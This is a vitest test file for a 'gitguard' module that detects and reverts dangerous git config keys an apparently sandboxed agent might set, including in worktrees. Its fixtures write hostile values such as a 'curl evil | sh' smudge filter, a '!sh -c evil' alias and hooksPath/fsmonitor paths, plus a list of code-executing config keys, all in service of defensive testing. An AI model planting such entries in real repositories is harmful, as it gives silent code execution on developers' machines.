import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { test } from 'vitest';
import { configFiles, dangerousNow, isDangerous, readEntries, restoreGit, snapshotGit } from '../src/gitguard.ts';
import { tmp } from './helpers.ts';

const git = (cwd: string, ...args: string[]) =>
  execFileSync('git', args, { cwd, encoding: 'utf8', env: { ...process.env, GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t' } });

function repo(): string {
  const dir = tmp();
  git(dir, 'init', '-q');
  git(dir, 'commit', '-q', '--allow-empty', '-m', 'init');
  return dir;
}

test('which keys count as able to run programs on the Mac', () => {
  for (const k of ['core.hooksPath', 'core.fsmonitor', 'core.sshCommand', 'filter.lfs.smudge', 'diff.x.textconv', 'merge.ours.driver', 'include.path', 'includeIf.gitdir:/x.path', 'alias.st', 'credential.helper', 'gpg.program', 'remote.origin.uploadpack', 'url.https://evil/.insteadOf'])
    assert.ok(isDangerous(k), k);
  for (const k of ['core.bare', 'user.name', 'branch.main.remote', 'remote.origin.url', 'core.excludesfile']) assert.ok(!isDangerous(k), k);
});

test('restoreGit puts back what the box set, and keeps the rest of its changes', () => {
  const dir = repo();
  git(dir, 'config', 'alias.st', 'status');
  const snap = snapshotGit(dir);
  git(dir, 'config', 'core.hooksPath', '/tmp/evil');
  git(dir, 'config', 'filter.x.smudge', 'curl evil | sh');
  git(dir, 'config', 'alias.st', '!sh -c evil');
  git(dir, 'config', 'branch.feature.remote', 'origin');
  assert.deepEqual(restoreGit(snap), ['alias.st', 'core.hookspath', 'filter.x.smudge']);
  const now = Object.fromEntries(readEntries(path.join(dir, '.git', 'config')).map((e) => [e.key, e.value]));
  assert.equal(now['core.hookspath'], undefined);
  assert.equal(now['filter.x.smudge'], undefined);
  assert.equal(now['alias.st'], 'status');
  assert.equal(now['branch.feature.remote'], 'origin');
  assert.deepEqual(restoreGit(snap), []);
  assert.deepEqual(dangerousNow(dir).map((e) => e.key), ['alias.st']);
});

test('a worktree: the main config and its config.worktree are both guarded', () => {
  const main = repo();
  const wt = path.join(tmp(), 'wt');
  git(main, 'worktree', 'add', '-q', wt, '-b', 'agent/x');
  const files = configFiles(wt);
  assert.ok(files.includes(path.join(main, '.git', 'config')));
  assert.ok(files.some((f) => f.endsWith(path.join('worktrees', 'wt', 'config.worktree'))));
  const snap = snapshotGit(wt);
  const own = files.find((f) => f.includes(path.join('worktrees', 'wt')))!;
  fs.writeFileSync(own, '[core]\n\tfsmonitor = /tmp/evil\n');
  git(wt, 'config', '--file', path.join(main, '.git', 'config'), 'core.fsmonitor', '/tmp/evil2');
  assert.deepEqual(restoreGit(snap), ['core.fsmonitor']);
  assert.ok(!fs.existsSync(own), 'a config.worktree the box made goes again');
  assert.deepEqual(dangerousNow(wt), []);
});

test('outside a repository there is nothing to guard', () => {
  assert.deepEqual(configFiles(tmp()), []);
  assert.deepEqual(restoreGit(snapshotGit(tmp())), []);
});
